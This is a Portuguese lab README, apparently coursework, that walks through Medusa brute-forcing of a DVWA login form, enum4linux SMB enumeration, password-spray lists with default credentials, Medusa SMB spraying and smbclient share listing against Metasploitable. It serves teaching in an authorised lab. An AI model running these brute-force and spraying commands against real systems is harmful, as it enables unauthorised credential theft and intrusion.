# Attack Medusa

## Visão Geral

Este repositório documenta uma sequência de testes de segurança focados em ataques de força bruta e enumeração em ambientes web e SMB. Os testes foram realizados em laboratório controlado, usando Kali Linux como atacante e Metasploitable como alvo. O objetivo é demonstrar exemplos práticos de exploração em serviços mal configurados e mostrar os principais comandos utilizados em um cenário corporativo simulado.

## 1. Ataque de força bruta em formulário de login web

Este exemplo usa o `medusa` para realizar um ataque de força bruta contra um formulário de login em uma aplicação web.

### Comando

```bash
medusa -h <IP do Target> -U users.txt -P pass.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' -t 6
```

### Descrição

- `-h <IP do Target>`: endereço do servidor alvo.
- `-U users.txt`: lista de usuários a ser testada.
- `-P pass.txt`: lista de senhas a ser testada.
- `-M http`: módulo HTTP do Medusa, usado para atacar formulários web.
- `-m PAGE:'/dvwa/login.php'`: caminho da página de login.
- `-m FORM:'username=^USER^&password=^PASS^&Login=Login'`: parâmetros do formulário com placeholders para usuário e senha.
- `-m 'FAIL=Login failed'`: texto de falha retornado pela aplicação quando o login é inválido.
- `-t 6`: número de threads concorrentes.

## 2. Simulando um cenário corporativo mal configurado

Neste cenário, utilizamos `enum4linux` para coletar informações de um host Windows/SMB exposto.

### Comando

```bash
enum4linux -a <IP do Target> | tee enum4_output.txt
```

### Descrição

- `-a`: executa uma série completa de verificações automaticamente.
- `tee enum4_output.txt`: grava a saída em `enum4_output.txt` para análise posterior.

## 3. Criando listas de usuários e senhas

Aqui são criadas listas básicas de usuários e senhas para uso em tentativas de autenticação SMB.

### Comandos

```bash
echo -e "user\nmsfadmin\nservice" > smb_users.txt

echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
```

### Descrição

- `smb_users.txt`: lista de nomes de usuário a serem testados.
- `senhas_spray.txt`: lista de senhas comuns para uso em um ataque de password spray.

## 4. Ataque SMB com Medusa

O próximo passo é usar `medusa` para testar autenticação SMB com as listas preparadas.

### Comando

```bash
medusa -h <IP_TARGET> -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

### Descrição

- `-M smbnt`: módulo SMB NTLM do Medusa.
- `-t 2`: número de threads ativas.
- `-T 50`: tempo limite para cada tentativa.

## 5. Testando acesso com smbclient

Após identificar credenciais válidas, use `smbclient` para listar compartilhamentos SMB no alvo.

### Comando

```bash
smbclient -L //<IP_Target> -U msfadmin
```

### Descrição

- `-L`: lista os compartilhamentos disponíveis no servidor SMB.
- `-U msfadmin`: tenta autenticar como o usuário `msfadmin`.

## Observações

- Sempre realize esses testes em ambientes autorizados, laboratórios ou sistemas sob seu controle.
- O uso de ferramentas de força bruta e enumeração em redes sem permissão é ilegal.
- Ajuste as listas de usuários e senhas de acordo com o contexto do alvo e as políticas de segurança.
